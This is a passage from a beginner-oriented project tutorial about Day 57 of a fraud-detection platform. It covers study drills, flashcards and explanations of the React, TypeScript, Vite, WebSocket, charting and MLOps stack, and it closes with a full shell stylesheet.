5. **Drill 5 — Proxy Path Rewriting:** Where does browser `GET /api/gateway/healthz` land locally when Vite dev runs?  
   *Solution:* Proxy strips `/api/gateway` -> `http://127.0.0.1:8080/healthz` (same-origin to browser, zero CORS!).
6. **Drill 6 — Functional State Queueing:** What does clicking `Trigger Triage` then `Reset` then `Trigger Decline` yield in `VirtualDomProbe`?  
   *Solution:* Cycle jumps `1 -> 2 -> 1 -> 2`, final score `89 / 100`, final band `DECLINED`, `<ShellHeader>` DOM identity unchanged!
7. **Drill 7 — Type Erasure Size:** How many bytes do `ShellViewMode` and `Phase5ModuleDescriptor` add to `index-DsfWu_4G.js`?  
   *Solution:* **`0 bytes`** — TypeScript erases all type aliases & interfaces cleanly at compile time.
8. **Drill 8 — TS7 `baseUrl` Migration:** Why did `tsc` fail with `TS5102` initially and what cured it?  
   *Solution:* TypeScript `7.1.2` removed `"baseUrl"`; removing `"baseUrl": "."` while keeping `"paths": { "@/*": ["./src/*"] }` resolved `@/*` cleanly with 0 errors.
9. **Drill 9 — `<StrictMode>` Double Render Check:** Why did `render(<App />)` in production NOT double-render?  
   *Solution:* React disables `<StrictMode>` dev purity checks automatically in `vite build` production output.
10. **Drill 10 — Zero-Mock Discipline Proof:** How many fake currency transactions exist in `BlankWorkspaceCanvas.tsx`?  
    *Solution:* **Zero (`0`)** — only `ACTIVE` / `NEXT_DAY_58` / `SCHEDULED` curriculum capability descriptors render before Day 59/64 live wiring.

---

## 23. Complete Day 57 Study Flashcards & Phase 5 Launch Certification Seal

| Card # | Question | Concise Verified Answer |
| :---: | :--- | :--- |
| **F1** | Exact React / TypeScript / Vite versions installed today? | `react@19.3.1`, `react-dom@19.3.1`, `typescript@7.1.2`, `vite@8.4.5`, `vitest@5.1.2` (`0` npm vulnerabilities). |
| **F2** | Core CS idea of Day 57's Virtual DOM? | `State changes -> React re-renders Virtual tree -> only the minimal diff commits to the real browser DOM.` |
| **F3** | Why Vite beats legacy bundlers on cold start? | Pre-bundles `node_modules` once (`Rolldown`) and serves `src/*.tsx` lazily via native browser ES Modules (`313ms` ready). |
| **F4** | Exact live HTTP probes verified on `127.0.0.1:15173`? | `GET /`, `/@vite/client`, `/src/main.tsx`, `/src/App.tsx` all returned `HTTP 200 OK` -> `DAY_57_REACT_VITE_SHELL_VERIFIED`. |
| **F5** | Exact Day 58 continuation without rewrite? | Add `TailwindCSS` + `Shadcn UI` mapping cleanly onto `--nv-*` tokens in `src/styles/tokens.css`. |

---

## 24. Zero-Knowledge Complete Phase 5 Stack Encyclopedia: Every Technology Used Across Days 57–70 Explained From Scratch

If you are coming from Python, SQL, or Go—and have **never touched modern frontend frameworks or MLOps pipelines before**—this chapter is your single complete textbook covering **every single stack across Phase 5 (`Days 57–70`)**: what problem created it, how it works conceptually and mathematically, a small concrete code snippet, and its exact job inside NOVARIS!

```mermaid
flowchart TB
    subgraph W9["Week 9 — Frontend Visibility Stack (Days 57–64)"]
        S1["React 19\nUI = f(state) Virtual DOM"]
        S2["TypeScript 7\nZero-Runtime Type Safety"]
        S3["Vite 8\n313ms Native ESM + Proxy"]
        S4["Vitest + JSDOM\n154ms Headless UI Specs"]
        S5["TailwindCSS + Shadcn UI\nUtility Tokens + Accessible UI"]
        S6["WebSockets (ws://)\nZero-Polling Full-Duplex Push"]
        S7["Apache ECharts\n60 FPS Canvas TPS + SHAP Bars"]
        S8["TanStack Query\nLive Server Cache + Retries"]
    end

    subgraph W10["Week 10 — Self-Improving MLOps Stack (Days 65–70)"]
        S9["Apache Airflow\nScheduled Nightly Retraining DAGs"]
        S10["MLflow Registry\nExperiment Tracking + Model Stages"]
        S11["Evidently AI\nPSI / KS Covariate & Model Drift"]
    end

    W9 -->|"Human Analyst Clicks Emit Ground-Truth Labels into Postgres fraud_reviews"| W10
    W10 -->|"Hot-Swap Validated ONNX Model Into Go/Fraud-ML (:8090)"| W9
```

| Day(s) | Technology Stack | Category | What It Replaces / Solves | Exact NOVARIS Purpose |
| :---: | :--- | :--- | :--- | :--- |
| **57+** | **React 19** (`react@19.3.1`) | UI Engine | Imperative `document.getElementById` spaghetti | Renders ops shell, live feed, SHAP workbench & checkout cleanly from immutable state. |
| **57+** | **TypeScript 7** (`7.1.2`) | Language | Silent JS `undefined` / type coercion bugs | Guarantees payment payloads, risk bands (`0-30/30-70/70-100`), & SHAP vectors match at compile time. |
| **57+** | **Vite 8** (`8.4.5`) | Dev Server & Bundler | Slow `20s` Webpack cold builds + dev CORS | Boots `:5173` in `313ms`, serves TSX natively via ESM, & proxies `/api/gateway` / `/api/fraud` / `/ws`. |
| **57+** | **Vitest 5 + JSDOM** | UI Test Harness | Slow flaky headless Chrome setup | Proves React shell, Virtual DOM identity & state transitions in `154ms` in Node.js. |
| **58** | **TailwindCSS** | Styling System | Huge hand-written conflicting `.css` files | Utility classes (`flex gap-4 p-4`) building responsive banking layouts rapidly on `--nv-*` tokens. |
| **58** | **Shadcn UI** | Component Primitives | Locked opaque UI component kits | Owned copy-paste accessible tables, dialogs, tabs & badges powered by Radix UI primitives. |
| **59** | **WebSockets (`ws://`)** | Transport Protocol | Wasteful `setInterval(fetch)` HTTP polling | Persistent full-duplex TCP frame channel pushing scored payments instantaneously to analyst screens. |
| **60–61** | **Apache ECharts** | Canvas Data Viz | Sluggish DOM `<svg>` charts freezing at 1,000+ points | GPU/Canvas engine drawing high-FPS live TPS/latency charts & horizontal TreeSHAP risk bars. |
| **64** | **TanStack Query** | Server State Sync | Broken manual `useEffect + fetch` loading flags | Caches, dedupes, retries & invalidates live Go Gateway + Fraud-ML API data (`zero mock data`). |
| **65–66** | **Apache Airflow** | Workflow Orchestrator | Brittle manual crontab Python scripts | Schedules directed acyclic graphs (`DAGs`) pulling analyst `fraud_reviews` labels to retrain nightly. |
| **67** | **MLflow Registry** | Model Lineage & Registry | Overwritten untracked `model_final_v2_REAL.onnx` files | Logs hyperparameters, `PR-AUC`, `schema_sha256` & promotes candidates `Staging -> Production`. |
| **68–69** | **Evidently AI** | ML Drift Surveillance | Silent model rot as attackers adapt patterns | Computes statistical **PSI**, **KS-test**, and prediction drift reports triggering automated retraining! |

---

## 25. Stack 1 Deep Dive (`Day 57`): React 19 — Components, JSX, Props, Hooks, Virtual DOM & Fiber Diffing

### 25.1 The Problem Before React (Why Vanilla JavaScript Breaks on Banking Consoles)
Imagine writing a fraud triage screen in plain HTML + JavaScript (`vanilla JS`). Whenever a flagged transaction switches from `REVIEW` (`54`) to `DECLINED` (`89`), you must manually remember to:
1. Update the score badge text (`54 -> 89`),
2. Remove `.badge-amber` CSS class and add `.badge-red`,
3. Increment the "Declined Count" counter at the top,
4. Remove the row from the active queue table,
5. Disable the "Approve Payment" button!

Forget **even step #2**, and an analyst sees a **green-looking `89` badge**—a dangerous human-factors failure!

### 25.2 React's Solution: UI as a Pure Mathematical Function
React flips the entire mental model into one formula:
$$\text{VirtualTree}_t = f(\text{Props}, \text{State}_t)$$
You describe **what screen corresponds to any given state**, just like calling `str()` on a Python dataclass. Whenever `useState` updates `State_t -> State_{t+1}`, React computes $\Delta = \text{diff}(\text{VirtualTree}_t, \text{VirtualTree}_{t+1})$ in memory and writes strictly $\Delta$ into the real browser DOM!

### 25.3 Five Core React Concepts Every Beginner Must Know
1. **JSX / TSX:** HTML-looking syntax inside TypeScript (`<button onClick={fn}>Click</button>`). Vite transforms JSX into standard function calls (`jsx('button', { onClick: fn, children: 'Click' })`). **Rule:** Use `className` (not HTML `class`, because `class` is a reserved JS keyword!).
2. **Components:** Pure functions starting with a **Capital Letter** (`function ShellHeader(...)`). Calling `<ShellHeader />` instructs React to track its own Fiber instance and hook state.
3. **Props (Read-Only Parent -> Child Data):** Flow strictly **one direction (downward)** like function arguments. Child components must never mutate `props`.
4. **Hooks (`useState`, `useEffect`):** Special React functions letting functional components remember state across renders (`useState`) or synchronize with external systems like Day 59 WebSockets (`useEffect`). **Strict Rule:** Only call Hooks at the top level—never inside `if` statements or loops!
5. **Keys (`key={item.id}`):** Unique immutable identity strings on mapped arrays (`PHASE5_CAPABILITY_SLOTS.map(slot => <article key={slot.id}>)`) so React tracks reordering/insertions cleanly without recreating DOM nodes unnecessarily.

---

## 26. Stack 2 Deep Dive (`Day 57`): TypeScript 7 — Static Type Checking, Type Erasure, Unions & Strict FinTech Null Safety

### 26.1 Why Plain JavaScript Is Dangerous for Financial Systems
In JavaScript, values change types silently at runtime:
```javascript
// JavaScript silent nightmare:
const amountCents = "5000";     // came from an <input> box as string!
const feeCents = 250;
const total = amountCents + feeCents; // "5000250" ($50,002.50 instead of $52.50!!)
```
And if an API payload renames `risk_score` -> `riskScore`, JavaScript happily renders `undefined / 100` (`NaN`) to the fraud analyst without warning until a customer screams!

### 26.2 How TypeScript Prevents That at Zero Runtime Cost
TypeScript runs a static compiler check (`tsc -b --noEmit`) **on your code before a browser ever opens**, then strips every `: number`, `interface`, and `type` cleanly (**Type Erasure = `0` bytes shipped to users**!):
```typescript
type RiskBand = 'CLEARED' | 'REVIEW' | 'DECLINED';

function computeTotalCents(amountCents: number, feeCents: number): number {
  return amountCents + feeCents; // Passing "5000" fails COMPILE immediately!
}
```
Notice the 4 strict compiler armor flags NOVARIS enabled on Day 57 in `tsconfig.app.json`:
- `"strict": true` — forbids implicit `any` and guards against `null`/`undefined` crashes (`strictNullChecks`).
- `"noUncheckedIndexedAccess": true` — accessing `shapFactors[0]` forces handling `undefined` (`shapFactors[0]?.feature`), preventing Day 61 UI crashes on empty arrays!
- `"verbatimModuleSyntax": true` & `"erasableSyntaxOnly": true` — aligns 1-to-1 with Vite 8's ultra-fast native transpiler (`Oxc`) with zero hidden runtime enum bloat.

---

## 27. Stack 3 Deep Dive (`Day 57`): Vite 8 — Native ES Modules, Cold-Boot Physics, HMR & Reverse Proxying

### 27.1 Plain-English Definition
A **Web Browser cannot run `.tsx` or `.ts` files directly**—Chrome only understands `.html`, `.css`, and `.js`. **Vite** is the translation engine sitting between your source folder (`frontend/src/`) and the browser (`http://127.0.0.1:5173`):
- During **Development (`npm run dev`)**: Instead of compiling your entire codebase upfront (`Webpack`), Vite pre-bundles stable `node_modules` dependencies once and compiles individual `.tsx` files **lazily over HTTP only when your browser requests them** (`313 ms` server boot!).
- During **Production (`npm run build`)**: Vite runs **Rolldown** (a native Rust-speed bundler) to minify, tree-shake dead functions, inline small CSS, hash filenames for CDN caching, and output static deployable files into `dist/` in **`156 ms`**!

### 27.2 Why Vite's `server.proxy` Eliminates CORS Pain
Web browsers enforce the **Same-Origin Policy (`SOP`)**: JavaScript running on `http://127.0.0.1:5173` cannot fetch `http://127.0.0.1:8080` directly unless the server attaches special `Access-Control-Allow-Origin` CORS headers. By routing `/api/gateway/*`, `/api/fraud/*`, and `/ws` through Vite's proxy (`vite.config.ts`), the **browser only ever talks to `:5173`**, while Vite forwards TCP traffic seamlessly to Go (`:8080`) and Fraud-ML (`:8090`).

---

## 28. Stack 4 Deep Dive (`Day 57`): Vitest 5, JSDOM & React Testing Library — Automated UI Reliability Without Chrome

- **Problem:** Clicking buttons manually after every edit doesn't scale—you miss subtle regressions (`Density button broke`, `Header remounted`). Launching a full Google Chrome window for every tiny unit test takes `10–20` seconds.
- **Solution (`Vitest + JSDOM + Testing Library`):**
  1. **Vitest:** Runs test files inside Node.js using the exact same Vite config/aliases (`@/`) cleanly.
  2. **JSDOM:** Implements W3C `document`, `window`, and event bubbling in JavaScript RAM so React mounts real virtual DOM nodes without needing pixels on a monitor (`154ms` for all `5` Day 57 tests!).
  3. **React Testing Library (`@testing-library/react`):** Queries elements the way **human users and screen readers** find them (`getByRole('tab', { name: 'Virtual DOM Probe' })`), guaranteeing accessibility AND functionality simultaneously!

---

## 29. Stacks 5 & 6 Preview (`Day 58`): TailwindCSS & Shadcn UI — Utility Design Systems & Accessible Owned Primitives

### 29.1 TailwindCSS (Utility-First Atomic Styling)
- **Traditional CSS Problem:** Inventing thousands of one-off class names (`.fraud-card-wrapper-inner-top-v2`) swells CSS files to megabytes because nobody dares delete old classes!
- **Tailwind Idea:** Write small single-purpose composable utilities directly on JSX elements:
  ```tsx
  <div className="flex items-center justify-between rounded-xl border border-slate-800 bg-slate-950/80 p-4">
  ```
- **Why Production Output Stays Tiny:** Tailwind scans your TSX files at build time and emits **ONLY** the exact CSS utilities you actually used—usually `< 10 kB` gzipped! Combined with Day 57's `--nv-*` variables in `tokens.css`, Day 58 turns our blank shell into a multi-pane banking console effortlessly.

### 29.2 Shadcn UI (`Accessible Owned UI Primitives`)
- Unlike heavyweight UI kits (`Material UI`, `Ant Design`) locked inside `node_modules` where overriding border colors feels painful, **Shadcn UI** copies clean TypeScript components (`Button`, `Badge`, `Card`, `Table`, `Dialog`, `Sheet`, `Tabs`) directly into your own `src/components/ui/` folder!
- Underneath, **Radix UI** handles gnarly browser edge cases automatically: keyboard `Esc` closing triage modals, focus trapping, screen-reader `aria-expanded` announcements, and portal z-index stacking—critical for fraud analysts reviewing `100+` alerts/hour via keyboard shortcuts!

---

## 30. Stack 7 Preview (`Day 59`): Full-Duplex WebSockets (`ws://`) vs Polling — Event Streaming Into the Browser

### 30.1 Why HTTP Short Polling Fails Real-Time Ops Consoles
Standard HTTP (`GET /v1/events`) is a **half-duplex question-and-answer** protocol: the server can NEVER speak unless the browser asks first!
- If an analyst dashboard polls every `200 ms`, **`50` open analyst browser tabs fire `250 req/sec` of mostly empty `"nothing changed"` requests** cleanly burning Gateway goroutines (`latency tax + wasted bandwidth`)!

### 30.2 How WebSocket (`RFC 6455`) Upgrades One Connection Into Full-Duplex Streaming
1. Browser sends one normal HTTP request with `Upgrade: websocket` and `Connection: Upgrade`.
2. Go Gateway (`:8080/ws`) answers **`HTTP 101 Switching Protocols`**.
3. The underlying **TCP socket stays open permanently**. Both sides push binary/JSON frames instantaneously (`O(1)` latency `< 5 ms` from Kafka payment verdict -> live browser row!) with tiny **`2–14 byte` frame headers** (versus `500–1,200 byte` HTTP headers per poll!).

```tsx
// Conceptual Day 59 hook preview (inside useEffect with StrictMode cleanup!):
useEffect(() => {
  const ws = new WebSocket(`${location.protocol === 'https:' ? 'wss:' : 'ws:'}//${location.host}/ws`);
  ws.onmessage = (evt) => setEvents((prev) => [JSON.parse(evt.data), ...prev].slice(0, 100));
  return () => ws.close(); // Tested twice automatically by Day 57's <StrictMode>!
}, []);
```

---

## 31. Stacks 8 & 9 Preview (`Days 60–61`): Apache ECharts (`HTML5 Canvas` Telemetry) & TreeSHAP Visual Attribution Bars

### 31.1 Why Apache ECharts Uses HTML5 `<canvas>` Over SVG for High-Frequency Banking Streams
- Libraries like Recharts build one `<rect>` / `<path>` SVG DOM node per data point. Rendering `10` live 60-second time-series curves = thousands of DOM mutations per second, stalling browser main threads!
- **Apache ECharts (`Day 60`)** renders cleanly onto a hardware-accelerated **HTML5 `<canvas>` bitmap**, updating high-frequency live **Throughput (`TPS`)** and **Fraud-ML Inference Latency (`P50 / P95 / P99 <= 12ms SLA threshold line`)** smoothly at `60 FPS` without swelling the DOM!

### 31.2 Day 61: Rendering Backend Lundberg TreeSHAP Inside ECharts
On **Day 50**, NOVARIS certified exact $O(TLD^2)$ **Lundberg TreeSHAP** returning additive log-odds risk contributions (`shap_values`) on every `POST /v1/score` & `POST /v1/explain`:
$$\phi_0 + \sum_{j=1}^{37} \phi_j(x) = z(x)$$
On **Day 61**, ECharts turns those backend JSON arrays into an intuitive horizontal **Red / Green SHAP Tug-of-War Waterfall Bar Chart** so fraud investigators visually understand why Payment `#TX-91024` hit score `62` (`REVIEW`):
- `+3.12 log-odds (Red -> Risk Up)`: `V14 = -6.59`
- `+1.41 log-odds (Red -> Risk Up)`: `velocity_5m = 9 txns`
- `-0.84 log-odds (Green -> Risk Down)`: `device_trust = 0.91`

---

## 32. Stack 10 Preview (`Days 63–64`): TanStack Query — Server Cache vs Client UI State (`Zero Mock Data`)

### 32.1 Separating Client State From Server State
Beginners often stuff API data into plain `useState` + `useEffect(() => { fetch(...).then(...) })` — immediately hitting **5 production bugs**:
1. Out-of-order response race conditions (slow old tab click overwrites newer request!).
2. Missing loading/error/retry backoff states.
3. Three components on one screen firing 3 duplicate `GET /v1/payments/reviews` calls.
4. Stale review table after an analyst clicks **`Confirm Fraud`**.

### 32.2 How `TanStack Query` (`useQuery` & `useMutation`) Solves All Four Cleanly
- **`Client State` (`useState`):** Local UI controls (`activeView`, `density`, open modal) owned **100% by the browser** (`Day 57`).
- **`Server State` (`TanStack Query`, `Day 64`):** Remote snapshots cached with stale-while-revalidate (`queryKey: ['fraud-reviews', status]`), automatic request deduplication, exponential retries, and **`queryClient.invalidateQueries()`** cleanly refreshing the queue immediately after an analyst submits a confirmed label!

---

## 33. Stack 11 Preview (`Days 65–66`): Apache Airflow — DAG Graph Theory, Scheduling, Retries & Nightly Fraud Retraining

### 33.1 Why Simple `cron` Breaks ML Pipelines
Suppose you try retraining your XGBoost fraud model with raw Linux `crontab`:
`0 2 * * * python extract_labels.py && python build_features.py && python train_xgb.py && python export_onnx.py`
If `train_xgb.py` fails at `02:14 AM` due to a transient Postgres lock timeout, raw `cron` does **NOT**:
- Retry only step 3 automatically without re-running expensive step 1,
- Show visual step-by-step logs & SLA alerts,
- Guarantee two runs never overwrite each other (`concurrency / max_active_runs`),
- Support one-click historical date range **backfills**.

### 33.2 Inside an Apache Airflow Directed Acyclic Graph (`DAG`)
A **DAG** is mathematically a directed graph $G = (V, E)$ containing **no directed cycles** ($v_1 \to v_2 \to \dots \to v_k \not\to v_1$):
- **Vertices ($V$):** Discrete idempotent ML tasks (`extract_verified_reviews`, `materialize_feast_features`, `train_candidate_xgb`, `export_and_verify_onnx`, `register_mlflow_model`).
- **Directed Edges ($E$):** Strict dependency ordering (`task_A >> task_B`: *"B cannot start until A succeeds"*). Acyclicity proves finite execution termination cleanly (`zero infinite pipeline deadlocks`)!

```python
# Conceptual Day 66 NOVARIS Nightly Retraining DAG preview:
extract_labels >> feast_materialize >> retrain_xgboost >> verify_onnx_parity >> log_to_mlflow
```

---

## 34. Stack 12 Preview (`Day 67`): MLflow Experiment Tracking & Model Registry (`Staging -> Production` Lineage)

### 34.1 Ending the "`xgb_final_v3_ACTUALLY_FINAL.onnx`" Crisis
In Phase 4 (`Days 46–47`), we carefully hashed our model artifact (`xgb_fraud_baseline_v1.onnx`) into `.meta.json`. As **Week 10 (`Day 66`)** begins retraining nightly on fresh analyst verdicts from `fraud_reviews`, hundreds of candidate runs accumulate!

### 34.2 How MLflow Gives Complete Model Auditability
1. **Tracking Server (`mlflow.log_param`, `mlflow.log_metric`, `mlflow.log_artifact`):** Permanently records every training run's Git commit hash, hyperparameters (`max_depth`, `scale_pos_weight`), evaluation metrics (`PR-AUC`, `ROC-AUC`, `Brier`, `3-Band Recall`), `schema_sha256` Feast fingerprint, and compiled `.onnx` binary.
2. **Model Registry (`Stages: None -> Staging -> Production -> Archived`):** Lets our automated pipeline **compare Challenger `v_{k+1}` vs Champion `v_k`** (`v_{k+1}.pr_auc >= v_k.pr_auc && v_{k+1}.onnx_parity <= 1e-5`) before promoting cleanly—AND allows **instant 1-click rollback** if a bad candidate ever misbehaves!

---

## 35. Stack 13 Preview (`Days 68–70`): Evidently AI — Covariate vs Concept Drift (`PSI`, `KS`, `Wasserstein`) & Closed-Loop Retraining

### 35.1 Why Fraud Models Decay Silently ("Zero Code Changed, Yet Fraud Caught Drops")
An ordinary HTTP web server behaves identically 12 months after deployment. An ML model does **NOT**, because attackers adapt continuously! Two distinct statistical failures occur:
1. **Covariate / Data Drift ($P_{\text{live}}(X) \ne P_{\text{train}}(X)$):** Cardholders shop during Black Friday (`amount` surges `3x`) or a mobile carrier rollout shifts `velocity_1h`—input distributions move away from what XGBoost learned cleanly!
2. **Concept Drift ($P_{\text{live}}(Y \mid X) \ne P_{\text{train}}(Y \mid X)$):** Yesterday's `$25` transaction from device `X` was safe; today fraudsters hijack device farms sending `$25` micro-probes—the *relationship* between features $X$ and true fraud label $Y$ changed!

### 35.2 Exact Statistical Metrics Computed by Evidently AI (`Day 68`)
- **Population Stability Index (`PSI`):** Partitions reference (`training`) vs current (`live`) distributions across quantile bins $b = 1 \dots B$:
  $$\text{PSI} = \sum_{b=1}^{B} \left(p_b^{\text{live}} - p_b^{\text{ref}}\right) \cdot \ln\left(\frac{p_b^{\text{live}}}{p_b^{\text{ref}}}\right)$$
  Industry FinTech rule of thumb:
  - $\text{PSI} < 0.10$: Stable (no significant drift)
  - $0.10 \le \text{PSI} < 0.25$: Moderate shift (warning alert)
  - $\text{PSI} \ge 0.25$: **Severe distribution drift** -> automatically trigger Airflow retraining + analyst review!
- **Two-Sample Kolmogorov-Smirnov (`KS`) Statistic:** Measures maximum vertical distance between empirical cumulative distribution functions (`ECDFs`):
  $$D_{\text{KS}} = \sup_{x} \left| F_{\text{live}}(x) - F_{\text{ref}}(x) \right|$$
  P-values `< 0.05` flag statistically significant feature shift automatically inside Evidently's HTML/JSON reports!

---

## 36. End-to-End Phase 5 Data & Closed-Loop Lifecycle (`Checkout -> WebSocket -> SHAP Triage -> Postgres -> Airflow -> MLflow -> Live Reload`)

Trace how **every single Phase 1–5 module** links together into ONE self-improving loop across Weeks 9 & 10:

```mermaid
sequenceDiagram
    actor Merchant as Day 63 Checkout Simulator
    participant GW as Go Gateway (:8080 + WS Hub)
    participant ML as Fraud-ML ONNX + SHAP (:8090)
    actor Analyst as Day 61 Triage UI (React 19 + ECharts)
    participant DB as PostgreSQL (fraud_reviews)
    participant Air as Days 65-68 Airflow + Evidently AI
    participant MLf as Day 67 MLflow Registry

    Merchant->>GW: POST /api/gateway/v1/payments ($4,200 order)
    GW->>ML: Sub-12ms ONNX Inference + TreeSHAP Factors
    ML-->>GW: Score = 62 (REVIEW band) + Top SHAP Drivers
    GW-->>Analyst: Day 59 Full-Duplex WebSocket Push (0ms poll lag!)
    Analyst->>GW: Inspects SHAP Waterfall & clicks "Confirm Fraud"
    GW->>DB: Writes immutable ground-truth label into fraud_reviews
    Note over Air,MLf: Nightly Schedule OR Evidently PSI >= 0.25 Drift Trigger
    Air->>DB: Extracts verified analyst labels cleanly
    Air->>MLf: Retrains XGBoost -> Verifies ONNX Parity -> Promotes Champion v_next
    MLf-->>ML: Day 69 Hot-Reloads Promoted .onnx Artifact Zero-Downtime!
```

Notice why **Day 57** matters so profoundly in that picture: **every single screen on the top right (`Checkout Simulator`, `WebSocket Feed`, `ECharts Telemetry`, `SHAP Triage Workbench`) lives inside the exact `frontend/` React 19 + TypeScript 7 + Vite 8 workspace stood up and certified today!**

---

## 37. Complete Extended Shell CSS Reference (`tokens.css` & `shell.css`) & Beginner Verification Checklist

For complete transparency and beginner study, below is the full [`frontend/src/styles/shell.css`](../../../frontend/src/styles/shell.css) stylesheet powering Day 57's responsive obsidian layout alongside a self-check summary:

```css
.nv-app-frame {
  position: relative;
  min-height: 100vh;
  display: flex;
  flex-direction: column;
  background:
    radial-gradient(circle at 12% -5%, rgba(0, 229, 255, 0.14), transparent 36%),
    radial-gradient(circle at 88% 8%, rgba(124, 77, 255, 0.14), transparent 34%),
    linear-gradient(180deg, #050914 0%, #070d1c 100%);
  overflow-x: clip;
}

.nv-app-frame::before {
  content: '';
  position: fixed;
  inset: 0;
  pointer-events: none;
  background-image: radial-gradient(rgba(148, 163, 184, 0.11) 1px, transparent 1px);
  background-size: 28px 28px;
  mask-image: linear-gradient(180deg, rgba(0, 0, 0, 0.55) 0%, transparent 85%);
  z-index: 0;
}

.nv-app-frame[data-density='compact'] .nv-main {
  gap: 1rem;
  padding-block: 1.15rem;
}

.nv-header {
  position: sticky;
  top: 0;
  z-index: 20;
  backdrop-filter: blur(16px);
  -webkit-backdrop-filter: blur(16px);
  background: var(--nv-bg-glass);
  border-bottom: 1px solid var(--nv-border-subtle);
}

.nv-header-inner {
  max-width: 1320px;
  margin: 0 auto;
  padding: 0.9rem var(--nv-space-page);
  display: flex;
  flex-wrap: wrap;
  align-items: center;
  justify-content: space-between;
  gap: 1rem;
}

.nv-brand {
  display: flex;
  align-items: center;
  gap: 0.85rem;
}

.nv-brand-mark {
  width: 40px;
  height: 40px;
  border-radius: 11px;
  display: grid;
  place-items: center;
  background: linear-gradient(135deg, rgba(0, 229, 255, 0.18), rgba(0, 230, 118, 0.12));
  border: 1px solid rgba(0, 229, 255, 0.35);
  box-shadow: var(--nv-shadow-glow);
}

.nv-brand-title-row {
  display: flex;
  align-items: center;
  gap: 0.55rem;
}

.nv-brand-name {
  margin: 0;
  font-size: 1.05rem;
  font-weight: 700;
  letter-spacing: 0.08em;
}

.nv-phase-pill {
  font-family: var(--nv-font-mono);
  font-size: 0.7rem;
  font-weight: 600;
  padding: 0.16rem 0.52rem;
  border-radius: 999px;
  color: var(--nv-accent-cyan);
  background: var(--nv-accent-cyan-soft);
  border: 1px solid rgba(0, 229, 255, 0.35);
}

.nv-brand-subtitle {
  margin: 0.1rem 0 0;
  font-size: 0.78rem;
  color: var(--nv-text-secondary);
}

.nv-header-controls {
  display: flex;
  flex-wrap: wrap;
  align-items: center;
  gap: 0.75rem;
}

.nv-live-pill {
  display: inline-flex;
  align-items: center;
  gap: 0.48rem;
  padding: 0.36rem 0.78rem;
  border-radius: 999px;
  background: var(--nv-accent-emerald-soft);
  border: 1px solid rgba(0, 230, 118, 0.34);
  font-family: var(--nv-font-mono);
  font-size: 0.74rem;
  font-weight: 600;
  color: var(--nv-accent-emerald);
}

.nv-live-dot {
  width: 8px;
  height: 8px;
  border-radius: 50%;
  background: var(--nv-accent-emerald);
  box-shadow: 0 0 0 0 rgba(0, 230, 118, 0.75);
  animation: nvPulse 2.2s infinite;
}

@keyframes nvPulse {
  0% { box-shadow: 0 0 0 0 rgba(0, 230, 118, 0.65); }
  70% { box-shadow: 0 0 0 8px rgba(0, 230, 118, 0); }
  100% { box-shadow: 0 0 0 0 rgba(0, 230, 118, 0); }
}

.nv-tablist {
  display: inline-flex;
  padding: 0.22rem;
  border-radius: var(--nv-radius-md);
  background: rgba(15, 23, 42, 0.9);
  border: 1px solid var(--nv-border-subtle);
  gap: 0.2rem;
}

.nv-tab-btn {
  border: 0;
  background: transparent;
  padding: 0.38rem 0.78rem;
  border-radius: var(--nv-radius-sm);
  font-size: 0.8rem;
  font-weight: 600;
  color: var(--nv-text-secondary);
  cursor: pointer;
  transition: background var(--nv-transition-fast), color var(--nv-transition-fast);
}

.nv-tab-btn:hover { color: var(--nv-text-primary); }

.nv-tab-btn[aria-selected='true'] {
  background: linear-gradient(135deg, rgba(0, 229, 255, 0.2), rgba(124, 77, 255, 0.2));
  color: var(--nv-text-primary);
  box-shadow: inset 0 0 0 1px rgba(0, 229, 255, 0.35);
}

.nv-tab-btn:focus-visible,
.nv-action-btn:focus-visible {
  outline: 2px solid var(--nv-accent-cyan);
  outline-offset: 2px;
}

.nv-density-btn {
  border: 1px solid var(--nv-border-subtle);
  background: var(--nv-bg-surface);
  border-radius: var(--nv-radius-sm);
  padding: 0.38rem 0.72rem;
  font-family: var(--nv-font-mono);
  font-size: 0.74rem;
  color: var(--nv-text-secondary);
  cursor: pointer;
  transition: border-color var(--nv-transition-fast), color var(--nv-transition-fast);
}

.nv-density-btn:hover {
  border-color: var(--nv-border-strong);
  color: var(--nv-text-primary);
}

.nv-main {
  position: relative;
  z-index: 1;
  flex: 1;
  width: 100%;
  max-width: 1320px;
  margin: 0 auto;
  padding: 1.75rem var(--nv-space-page) 2.5rem;
  display: flex;
  flex-direction: column;
  gap: 1.5rem;
}

.nv-hero-panel {
  background: linear-gradient(145deg, rgba(17, 28, 51, 0.9), rgba(11, 19, 36, 0.94));
  border-radius: var(--nv-radius-lg);
  box-shadow: var(--nv-shadow-panel);
  padding: clamp(1.25rem, 2.5vw, 2rem);
  display: grid;
  grid-template-columns: minmax(0, 1.55fr) minmax(0, 1fr);
  gap: 1.5rem;
  align-items: center;
}

.nv-slot-grid {
  display: grid;
  grid-template-columns: repeat(3, minmax(0, 1fr));
  gap: 1rem;
}

.nv-slot-card {
  background: var(--nv-bg-surface);
  border: 1px solid var(--nv-border-subtle);
  border-radius: var(--nv-radius-md);
  padding: 1.15rem 1.2rem;
  display: flex;
  flex-direction: column;
  gap: 0.55rem;
  transition: transform var(--nv-transition-fast), border-color var(--nv-transition-fast);
}

.nv-slot-card:hover {
  transform: translateY(-2px);
  border-color: var(--nv-border-strong);
}

.nv-slot-card[data-status='ACTIVE'] {
  border-color: rgba(0, 230, 118, 0.42);
  background: linear-gradient(160deg, rgba(0, 230, 118, 0.07), rgba(11, 19, 36, 0.98));
}

.nv-probe-card {
  background: var(--nv-bg-surface);
  border-radius: var(--nv-radius-lg);
  box-shadow: var(--nv-shadow-panel);
  padding: 1.4rem;
  display: grid;
  grid-template-columns: minmax(0, 1.2fr) minmax(0, 1fr);
  gap: 1.4rem;
}

.nv-footer {
  position: relative;
  z-index: 1;
  border-top: 1px solid var(--nv-border-subtle);
  background: rgba(5, 9, 20, 0.82);
}

@media (max-width: 980px) {
  .nv-hero-panel,
  .nv-probe-card,
  .nv-blueprint-box { grid-template-columns: 1fr; }
  .nv-slot-grid { grid-template-columns: repeat(2, minmax(0, 1fr)); }
}

@media (max-width: 640px) {
  .nv-slot-grid,
  .nv-telemetry-grid { grid-template-columns: 1fr; }
}
```

### Final Beginner Readiness Checklist (Check Before Starting Day 58):
- [x] Can explain why **React Fiber** diffs trees in $O(n)$ instead of $O(n^3)$ exact tree edit distance.
- [x] Can explain why **Vite 8** starts in `313ms` using native browser ESM instead of bundling upfront.
- [x] Can explain **zero-runtime type erasure** in TypeScript 7 (`strict: true`, no `baseUrl`, `0` JS bytes added).
